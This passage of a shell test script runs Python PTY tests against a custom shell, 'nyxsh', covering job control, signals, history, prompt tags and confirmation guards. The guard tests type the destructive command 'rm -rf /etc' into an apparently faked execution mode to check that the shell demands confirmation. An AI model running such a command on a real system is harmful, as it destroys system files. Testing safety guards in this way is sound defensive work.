    s.line("fg")
    s.expect(r"sleep 30")
    s.drain(0.5)
    s.mark()
    s.send("\x03")
    s.prompt(5)
    s.run("echo ST=$?", "ST=130")


@test("`bg` resumes a stopped job in the background and the shell stays usable")
def _(s):
    start_job(s)
    s.send("\x1a")
    s.expect("Stopped")
    s.prompt()
    s.line("bg")
    s.expect(r"\[1\]\+\s+sleep 30 &")
    s.prompt()
    s.run('echo MA""RK3', "MARK3")
    s.line("jobs")
    s.expect(r"Running\s+sleep 30")
    s.prompt()
    s.line("fg")
    s.drain(0.4)
    s.mark()
    s.send("\x03")
    s.prompt(5)


@test("a background job is announced and later reported as Done")
def _(s):
    s.line("sleep 0.3 &")
    s.expect(r"\[1\]\s+\d+")
    s.prompt()
    time.sleep(1.0)
    s.line("")
    s.expect(r"\[1\]\+\s+Done\s+sleep 0\.3")
    s.prompt()


@test("exit status: `false` then $? is 1")
def _(s):
    s.line("false")
    s.prompt()
    s.run("echo ST=$?", "ST=1")


@test("pipe + redirect + cat in the working directory")
def _(s):
    s.line("touch src_a other_b")
    s.prompt()
    s.line("ls | grep src > out.txt")
    s.prompt()
    s.run("cat out.txt", r"src_a")


@test("a foreground program that reads the terminal works (no SIGTTIN stall)")
def _(s):
    s.line("cat")
    s.drain(0.5)
    s.send("hello-tty\r")
    s.expect(r"hello-tty.*hello-tty")
    s.send("\x04")
    s.prompt()


@test("Ctrl-C kills every stage of a pipeline")
def _(s):
    start_job(s, "sleep 30 | cat")
    s.send("\x03")
    s.prompt(5)
    s.run("echo ST=$?", "ST=130")


@test("the shell ignores SIGINT and SIGTSTP sent straight to it")
def _(s):
    s.line("kill -INT $$")
    s.drain(0.5)
    s.line("kill -TSTP $$")
    s.drain(0.5)
    assert s.alive(), "shell died or stopped"
    s.run('echo MA""RK4', "MARK4")


@test("`exit` warns once about stopped jobs, then exits")
def _(s):
    start_job(s)
    s.send("\x1a")
    s.expect("Stopped")
    s.prompt()
    s.line("exit")
    s.expect(r"stopped jobs")
    s.prompt()
    s.line("exit")
    code = s.wait_exit(5)
    assert code is not None, "shell did not exit on the second `exit`"


@test("Ctrl-D on an empty prompt exits with status 0")
def _(s):
    s.send("\x04")
    code = s.wait_exit(5)
    assert code == 0, "exit status was %r" % (code,)


@test("history: Up arrow recalls the previous command")
def _(s):
    s.run('echo MA""RK9', "MARK9")
    s.send("\x1b[A")
    s.drain(0.3)
    s.send("\r")
    s.expect("MARK9")
    s.prompt()


# --------------------------------------------------------------------------
# nyxsh-specific behaviour
# --------------------------------------------------------------------------

@test("prompt shows the working directory", nyx_only=True)
def _(s):
    s.line("cd /tmp")
    s.expect(r"\[/tmp\]")
    s.prompt()


@test("prompt shows the last exit status", nyx_only=True)
def _(s):
    s.line("false")
    s.prompt()
    s.line("")
    s.expect(r"✘ 1")
    s.prompt()


@test("prompt shows the number of jobs", nyx_only=True)
def _(s):
    start_job(s)
    s.send("\x1a")
    s.expect("Stopped")
    s.expect(r"⚙ 1")
    s.prompt()
    s.line("fg")
    s.drain(0.4)
    s.mark()
    s.send("\x03")
    s.prompt(5)


@test("admin commands print their tables", nyx_only=True)
def _(s):
    for cmd, pat in (("sysinfo", "Memory"), ("disk", "Filesystem"), ("procs -n 3", "PID"),
                     ("net", "Interface"), ("ports", "Proto"), ("users", "User")):
        s.run(cmd, pat, timeout=8)


@test("a structured pipeline prints a table at the terminal", nyx_only=True)
def _(s):
    s.run("procs | where cpu ge 0 | first 2", "PID", timeout=8)
    s.run("procs | count", r"\n\s*\d+\s*\n", timeout=8)


@test("Ctrl-C stops `watch` and the shell survives", nyx_only=True)
def _(s):
    s.line('watch -n 1 echo WAT""CH')
    s.expect("WATCH", timeout=5)
    s.send("\x03")
    s.prompt(5)
    assert s.alive(), "shell died"
    s.run("echo ST=$?", "ST=130")


@test("health prints a table at the terminal", nyx_only=True)
def _(s):
    s.run("health", "Check", timeout=20)


@test("edit: shows the diff, asks, and applies on 'y'", nyx_only=True, editor="sed -i s/foo/bar/")
def _(s):
    s.line("printf 'foo\\n' > f.conf")
    s.prompt()
    s.line("edit f.conf")
    s.expect(r"Apply this change", timeout=8)
    s.send("y\r")
    s.expect(r"saved as change #1", timeout=8)
    s.prompt()
    s.run("cat f.conf", r"bar")


@test("edit: answering 'n' discards the change", nyx_only=True, editor="sed -i s/foo/bar/")
def _(s):
    s.line("printf 'foo\\n' > f.conf")
    s.prompt()
    s.line("edit f.conf")
    s.expect(r"Apply this change", timeout=8)
    s.send("n\r")
    s.expect(r"discarded", timeout=8)
    s.prompt()
    s.run("cat f.conf", r"foo")
    s.run("changes | count", r"\n\s*0\s*\n", timeout=8)


@test("undo: previews, asks, and restores the file", nyx_only=True, editor="sed -i s/foo/bar/")
def _(s):
    s.line("printf 'foo\\n' > f.conf")
    s.prompt()
    s.line("edit f.conf")
    s.expect(r"Apply this change", timeout=8)
    s.send("y\r")
    s.expect(r"saved as change #1", timeout=8)
    s.prompt()
    s.line("undo")
    s.expect(r"Apply 1 undo step", timeout=8)
    s.send("y\r")
    s.expect(r"undone #1", timeout=8)
    s.prompt()
    s.run("cat f.conf", r"foo")


HOST = open("/proc/sys/kernel/hostname").read().strip()
PROD = 'environment = "prod"\n'


@test("prompt shows the PROD tag on a production host", nyx_only=True, policy=PROD)
def _(s):
    s.line("")
    s.expect(r"PROD", timeout=5)
    s.prompt()


@test("prompt shows the staging tag", nyx_only=True, policy='environment = "staging"\n')
def _(s):
    s.line("")
    s.expect(r"\[staging\]", timeout=5)
    s.prompt()


@test("prod: a changing command needs the hostname; a wrong answer cancels", nyx_only=True, fake=True, policy=PROD)
def _(s):
    start = len(s.clean())
    s.line("svc restart nginx")
    s.expect(r"PRODUCTION host", timeout=8)
    s.expect(r"Type the hostname", timeout=5)
    s.send("not-the-host\r")
    s.expect(r"cancelled", timeout=5)
    s.prompt()
    assert "EXECUTED" not in s.since(start), "the command ran despite a wrong answer"
    s.line("svc restart nginx")
    s.expect(r"Type the hostname", timeout=8)
    s.send(HOST + "\r")
    s.expect(r"EXECUTED-systemctl", timeout=8)
    s.prompt()


@test("prod: the destructive-command guard wants the hostname, not 'yes'", nyx_only=True, fake=True, policy=PROD)
def _(s):
    s.line("rm -rf /etc")
    s.expect(r"Type the hostname", timeout=8)
    s.send("yes\r")
    s.expect(r"aborted", timeout=5)
    s.prompt()
    s.line("rm -rf /etc")
    s.expect(r"Type the hostname", timeout=8)
    s.send(HOST + "\r")
    s.expect(r"EXECUTED-rm", timeout=8)
    s.prompt()


@test("history records status and duration", nyx_only=True)
def _(s):
    s.run('echo MA""RK7', "MARK7")
    s.line("false")
    s.prompt()
    s.run("history search RK7 | count", r"\n\s*1\s*\n", timeout=8)
    s.run("history --failed | count", r"\n\s*1\s*\n", timeout=8)
    s.line("sleep 0.3")
    s.prompt()
    s.run('history | where command eq "sleep 0.3" | where ms gt 250 | count', r"\n\s*1\s*\n", timeout=8)


@test("history keeps private and credential-looking lines out", nyx_only=True)
def _(s):
    s.run(' echo MA""RK8', "MARK8")
    s.run("echo password=hunter2", "password=hunter2")
    s.run("history search hunter | count", r"\n\s*0\s*\n", timeout=8)
    s.run("history search RK8 | count", r"\n\s*0\s*\n", timeout=8)


@test("history can be switched off by the policy", nyx_only=True, policy="[history]\nenabled = false\n")
def _(s):
    s.run('echo MA""RK9', "MARK9")
    s.run("history --all | count", r"\n\s*0\s*\n", timeout=8)


@test("runbook export turns the session into a script", nyx_only=True)
def _(s):
    s.line("touch f.txt")
    s.prompt()
    s.run("runbook export", r"touch f\.txt \|\| exit 1", timeout=8)


@test("safety guard asks first: 'no' aborts, 'yes' runs (fake rm)", nyx_only=True, fake=True)
def _(s):
    start = len(s.clean())
    s.line("rm -rf /etc")
    s.expect(r"Type 'yes'")
    s.send("no\r")
    s.expect("aborted")
    s.prompt()
    assert "EXECUTED" not in s.since(start), "command ran even though the answer was 'no'"
    s.run("echo ST=$?", "ST=1")
    s.line("rm -rf /etc")
    s.expect(r"Type 'yes'")
    s.send("yes\r")
    s.expect("EXECUTED-rm")
    s.prompt()


@test("tab completes a builtin name", nyx_only=True)
def _(s):
    s.mark()
    s.send("sysi\t")
    s.drain(0.6)
    assert "sysinfo" in s.since(s.pos), "completion did not produce 'sysinfo'"
    s.send("\x03")
    s.drain(0.2)


@test("tab completes svc actions", nyx_only=True)
def _(s):
    s.mark()
    s.send("svc rest\t")
    s.drain(0.6)
    assert "restart" in s.since(s.pos), "completion did not produce 'restart'"
    s.send("\x03")
    s.drain(0.2)


# --------------------------------------------------------------------------

def main():
    if not os.path.exists(SHELL):
        print("cannot find %s (build it first: cargo build --release)" % SHELL, file=sys.stderr)
        return 2
    colour = sys.stdout.isatty()
    G, R, Y, Z = ("\x1b[32m", "\x1b[31m", "\x1b[33m", "\x1b[0m") if colour else ("", "", "", "")
    print("nyxsh under test: %s" % SHELL)
    if GENERIC:
        print("(generic mode: nyxsh-specific tests are skipped)")
    passed = failed = skipped = 0
    for name, nyx_only, fake, editor, policy, fn in TESTS:
        if FILTER and FILTER not in name:
            continue
        if GENERIC and nyx_only:
            skipped += 1
            print("  %sSKIP%s %s" % (Y, Z, name))
            continue
        s = Session(fake=fake, editor=editor, policy=policy)
        try:
            s.prompt(10)  # startup
            fn(s)
            passed += 1
            print("  %sPASS%s %s" % (G, Z, name))
        except Exception as e:
            failed += 1
            print("  %sFAIL%s %s" % (R, Z, name))
            detail = str(e) if isinstance(e, (Timeout, AssertionError)) else traceback.format_exc()
            print("        " + detail.replace("\n", "\n        "))
        finally:
            s.close()
    print("\n%d passed, %d failed, %d skipped" % (passed, failed, skipped))
    return 1 if failed else 0


if __name__ == "__main__":
    sys.exit(main())
NYX_PY_EOF
        python3 "$TMP/interactive_test.py" "$NYXSH" ${PTY_FILTER:+-k "$PTY_FILTER"} || PTY_RC=1
    else
        echo "python3 not found: skipping the terminal tests" >&2
        PTY_RC=2
    fi
fi

echo
if [ "$SHELL_RC" = 0 ] && [ "$PTY_RC" = 0 ]; then
    echo "ALL TESTS PASSED"; exit 0
fi
echo "SOME TESTS FAILED"
[ "$PTY_RC" = 2 ] && exit 2
exit 1
